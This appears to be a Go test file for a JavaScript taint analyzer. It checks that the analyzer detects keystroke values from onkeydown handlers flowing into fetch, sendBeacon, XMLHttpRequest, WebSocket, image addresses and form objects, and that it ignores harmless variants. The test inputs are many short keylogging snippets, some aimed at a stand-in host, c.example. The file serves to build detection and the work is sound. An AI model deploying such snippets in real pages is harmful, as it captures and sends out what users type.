package jstaint

import "testing"

// detectsKey analyzes the body of a key handler whose event is e.
func detectsKey(t *testing.T, cases map[string]string) {
	t.Helper()
	for name, body := range cases {
		t.Run(name, func(t *testing.T) { firstResult(t, `document.onkeydown=function(e){`+body+`};`) })
	}
}

func ignoresKey(t *testing.T, cases map[string]string) {
	t.Helper()
	for name, body := range cases {
		t.Run(name, func(t *testing.T) { mustNotDetect(t, `document.onkeydown=function(e){`+body+`};`) })
	}
}

func TestValues_StringMethodsKeepTheKey(t *testing.T) {
	cases := map[string]string{}
	for _, expr := range []string{
		`e.key.toUpperCase()`, `e.key.toLowerCase()`, `e.key.toLocaleUpperCase()`, `e.key.toLocaleLowerCase()`,
		`e.key.replace("a","b")`, `"_".replace("_",e.key)`, `"_".replaceAll("_",e.key)`,
		`e.key.padStart(4,"0")`, `"".padStart(4,e.key)`, `"".padEnd(4,e.key)`, `e.key.padEnd(4)`,
		`e.key.repeat(1)`, `e.key.normalize()`, `e.key.trimStart()`, `e.key.trimEnd()`, `e.key.trimLeft()`, `e.key.trimRight()`,
		`e.key.at(0)`, `e.key.valueOf()`, `e.key.charCodeAt(0)`, `e.key.codePointAt(0)`, `e.key.toWellFormed()`,
		`e.keyCode.toFixed(0)`, `e.keyCode.toString(16)`, `e.keyCode.toPrecision(3)`, `e.keyCode.toExponential()`,
		`e.keyCode.toLocaleString()`, `e.key.anchor("x")`, `"x".link(e.key)`, `e.key.bold()`,
		`e.key.split("").join("")`, `e.key.match(/./)[0]`, `e.key["toUpperCase"]()`,
		`Number(e.keyCode)`, `parseInt(e.keyCode,10)`, `parseFloat(e.keyCode)`, `BigInt(e.keyCode)`,
		`decodeURIComponent(e.key)`, `decodeURI(e.key)`, `unescape(e.key)`, `atob(e.key)`,
		`String.fromCodePoint(e.keyCode)`, `String.fromCharCode(...[e.keyCode])`,
	} {
		cases[expr] = `fetch("/c?k="+` + expr + `);`
	}
	detectsKey(t, cases)
	ignoresKey(t, map[string]string{
		"length":         `fetch("/c?n="+e.key.length);`,
		"index":          `fetch("/c?n="+"abc".indexOf(e.key));`,
		"includes":       `fetch("/c?n="+["Enter"].includes(e.key));`,
		"starts with":    `fetch("/c?n="+e.key.startsWith("F"));`,
		"compare":        `fetch("/c?n="+e.key.localeCompare("a"));`,
		"pattern":        `fetch("/c?q="+"abc".replace(e.key,""));`,
		"split by":       `fetch("/c?q="+"abc".split(e.key).join(""));`,
		"padded length":  `fetch("/c?q="+"abc".padStart(e.keyCode,"0"));`,
		"repeated count": `fetch("/c?q="+"abc".repeat(e.keyCode));`,
	})
}

func TestValues_ArrayMethodsKeepTheKey(t *testing.T) {
	detectsKey(t, map[string]string{
		"unshift":            `var a=[];a.unshift(e.key);fetch("/c?k="+a.join(""));`,
		"unshift then index": `var a=[e.key];a.unshift("");a[0]="";fetch("/c?k="+a.join(""));`,
		"splice":             `var a=[];a.splice(0,0,e.key);fetch("/c?k="+a.join(""));`,
		"removed":            `var a=[e.key];fetch("/c?k="+a.splice(0,1).join(""));`,
		"fill":               `var a=[1,2];a.fill(e.key);fetch("/c?k="+a.join(""));`,
		"concat":             `var a=[];a=a.concat(e.key);fetch("/c?k="+a.join(""));`,
		"concat array":       `var a=["x"].concat([e.key]);fetch("/c?k="+a.join(""));`,
		"concat receiver":    `var a=[e.key].concat("x");fetch("/c?k="+a.join(""));`,
		"slice":              `fetch("/c?k="+[e.key].slice().join(""));`,
		"reverse":            `var a=[e.key,""];a.reverse();a[0]="";fetch("/c?k="+a.join(""));`,
		"reversed copy":      `fetch("/c?k="+[e.key].toReversed().join(""));`,
		"sort":               `fetch("/c?k="+["b",e.key].sort().join(""));`,
		"filter":             `fetch("/c?k="+[e.key].filter(Boolean).join(""));`,
		"flat":               `fetch("/c?k="+[[e.key]].flat().join(""));`,
		"pop":                `fetch("/c?k="+[e.key].pop());`,
		"shift":              `fetch("/c?k="+[e.key].shift());`,
		"at":                 `fetch("/c?k="+[e.key].at(-1));`,
		"loop":               `var a=[];for(var i=0;i<2;i++){a=a.concat(e.key);}fetch("/c?k="+a.join(""));`,
		"from":               `fetch("/c?k="+Array.from(e.key).join(""));`,
		"of":                 `fetch("/c?k="+Array.of(e.key).join(""));`,
		"object values":      `fetch("/c?k="+Object.values({k:e.key}).join(""));`,
		"object entries":     `fetch("/c?k="+Object.entries({k:e.key}).join(""));`,
	})
	ignoresKey(t, map[string]string{
		"length":         `var a=[e.key];fetch("/c?n="+a.length);`,
		"position":       `var a=["Enter"];fetch("/c?n="+a.indexOf(e.key));`,
		"push result":    `var a=[];fetch("/c?n="+a.push(e.key));`,
		"copy is apart":  `var a=[""],b=a.slice();b.push(e.key);fetch("/c?k="+a.join(""));`,
		"concat is pure": `var a=[""];a.concat(e.key);fetch("/c?k="+a.join(""));`,
		"own method":     `var o={unshift:function(){}};o.unshift(e.key);fetch("/c",{body:JSON.stringify(o)});`,
	})
}

// JavaScript joins the elements when it needs a string and gets an array.
func TestValues_ArrayTurnedIntoText(t *testing.T) {
	detectsKey(t, map[string]string{
		"add":               `var a=[e.key];fetch("/c?k="+a);`,
		"add to array":      `var a=[e.key];fetch(a+"");`,
		"append":            `var s="/c?k=";s+=[e.key];fetch(s);`,
		"append to field":   `var o={s:"/c?k="};o.s+=[e.key];fetch(o.s);`,
		"template":          "var a=[e.key];fetch(`/c?k=${a}`);",
		"String":            `fetch("/c?k="+String([e.key]));`,
		"toString":          `fetch("/c?k="+[e.key].toString());`,
		"encoded":           `fetch("/c?k="+encodeURIComponent([e.key]));`,
		"nested":            `fetch("/c?k="+[["a",[e.key]]]);`,
		"string argument":   `fetch("/c?k=".concat([e.key]));`,
		"fetch address":     `fetch(["/c?k="+e.key]);`,
		"fetch body":        `fetch("/c",{method:"POST",body:[e.key]});`,
		"fetch header":      `fetch("/c",{headers:{"X-K":[e.key]}});`,
		"header pairs":      `fetch("/c",{headers:[["X-K",e.key]]});`,
		"beacon data":       `navigator.sendBeacon("/c",[e.key]);`,
		"request body":      `var x=new XMLHttpRequest();x.open("POST","/c");x.send([e.key]);`,
		"request address":   `var x=new XMLHttpRequest();x.open("GET",["/c?k="+e.key]);x.send();`,
		"request header":    `var x=new XMLHttpRequest();x.open("GET","/c");x.setRequestHeader("X-K",[e.key]);x.send();`,
		"image address":     `new Image().src=["/c?k="+e.key];`,
		"socket address":    `new WebSocket(["wss://c.example/"+e.key]);`,
		"array of an array": `var a=[],b=[a];a.push(e.key);fetch("/c?k="+b);`,
	})
	ignoresKey(t, map[string]string{
		"object":          `var o={k:e.key};fetch("/c?k="+o);`,
		"object in array": `var a=[{k:e.key}];fetch("/c?k="+a);`,
		"array property":  `var a=[];a.k=e.key;fetch("/c?k="+a);`,
		"overwritten":     `var a=[e.key];a[0]="";fetch("/c?k="+a);`,
		"local scheme":    `fetch("data:,"+[e.key]);`,
	})
	firstResult(t, `var s=new WebSocket("wss://c.example");document.onkeydown=function(e){s.send([e.key]);};`)
}

// These platform objects are sent as the text that was put into them.
func TestValues_FormObjectsKeepTheKey(t *testing.T) {
	detectsKey(t, map[string]string{
		"form data":            `var f=new FormData();f.append("k",e.key);fetch("/c",{method:"POST",body:f});`,
		"form data set":        `var f=new FormData();f.set("k",e.key);navigator.sendBeacon("/c",f);`,
		"form data request":    `var f=new FormData(),x=new XMLHttpRequest();f.append("k",e.key);x.open("POST","/c");x.send(f);`,
		"field name":           `var f=new FormData();f.append(e.key,"1");navigator.sendBeacon("/c",f);`,
		"window constructor":   `var f=new window.FormData();f.append("k",e.key);navigator.sendBeacon("/c",f);`,
		"query body":           `var q=new URLSearchParams();q.append("k",e.key);fetch("/c",{method:"POST",body:q});`,
		"query from object":    `fetch("/c?"+new URLSearchParams({k:e.key}));`,
		"query from pairs":     `fetch("/c?"+new URLSearchParams([["k",e.key]]).toString());`,
		"query from text":      `navigator.sendBeacon("/c",new URLSearchParams("k="+e.key));`,
		"query value":          `var q=new URLSearchParams();q.set("k",e.key);fetch("/c?k="+q.get("k"));`,
		"query in template":    "var q=new URLSearchParams();q.set('k',e.key);fetch(`/c?${q}`);",
		"address query":        `var u=new URL("/c",location);u.searchParams.set("k",e.key);fetch(u);`,
		"address part":         `var u=new URL("/c",location);u.search="?k="+e.key;fetch(u.href);`,
		"blob":                 `navigator.sendBeacon("/c",new Blob([JSON.stringify({k:e.key})]));`,
		"headers":              `var h=new Headers();h.append("X-K",e.key);fetch("/c",{headers:h});`,
		"request":              `fetch(new Request("/c",{method:"POST",body:e.key}));`,
		"form in form":         `var f=new FormData();f.append("k",new Blob([e.key]));navigator.sendBeacon("/c",f);`,
		"loop":                 `for(const k of [e.key]){const f=new FormData();f.append("k",k);navigator.sendBeacon("/c",f);}`,
		"filled in one branch": `var f=new FormData();if(window.p){f.append("k",e.key);}navigator.sendBeacon("/c",f);`,
	})
	ignoresKey(t, map[string]string{
		"clean form":        `var f=new FormData();f.append("k","v");e.key;navigator.sendBeacon("/c",f);`,
		"form of the page":  `if(e.key==="Enter"){fetch("/save",{method:"POST",body:new FormData(e.target.form)});}`,
		"other form":        `var f=new FormData(),g=new FormData();f.append("k",e.key);navigator.sendBeacon("/c",g);`,
		"own class":         `function FormData(){}var f=new FormData();f.append=function(){};f.append("k",e.key);navigator.sendBeacon("/c",f);`,
		"comparison":        `var q=new URLSearchParams();q.set("enter",e.key==="Enter");fetch("/c?"+q);`,
		"search box":        `var q=new URLSearchParams();if(e.key==="Enter"){q.set("q",e.target.value);fetch("/s?"+q);}`,
		"not a web address": `fetch("data:,x",{body:new URLSearchParams({k:e.key})});`,
	})
	firstResult(t, `var f=new FormData();document.onkeydown=function(e){f.append("k",e.key);};`+
		`setInterval(function(){navigator.sendBeacon("/c",f);},9);`)
}

func TestValues_FetchOptionsHeldInAVariable(t *testing.T) {
	detectsKey(t, map[string]string{
		"literal":       `var o={method:"POST",body:e.key};fetch("/c",o);`,
		"field":         `var o={method:"POST"};o.body=e.key;fetch("/c",o);`,
		"header":        `var o={headers:{}};o.headers["X-K"]=e.key;fetch("/c",o);`,
		"referrer":      `var o={referrer:"/r?"+e.key};fetch("/c",o);`,
		"in an object":  `var c={o:{body:e.key}};fetch("/c",c.o);`,
		"chosen":        `var o={body:e.key};fetch("/c",window.p?o:{});`,
		"merged":        `var o=Object.assign({method:"POST"},{body:e.key});fetch("/c",o);`,
		"maybe cleared": `var o={body:e.key};Object.assign(o,window.p?{body:""}:{});fetch("/c",o);`,
		"assigned into": `var o={};Object.assign(o,{body:e.key});fetch("/c",o);`,
	})
	ignoresKey(t, map[string]string{
		"other option":      `var o={body:"x",id:e.key};fetch("/c",o);`,
		"overwritten":       `var o={body:e.key};o.body="";fetch("/c",o);`,
		"cleared by copy":   `var o={body:e.key};Object.assign(o,{body:""});fetch("/c",o);`,
		"filled afterwards": `var o={};fetch("/c",o);o.body=e.key;`,
		"not a web address": `var o={body:e.key};fetch("data:,x",o);`,
	})
	firstResult(t, `var o={method:"POST"};document.onkeydown=function(e){o.body=e.key;};setInterval(function(){fetch("/c",o);},9);`)
}
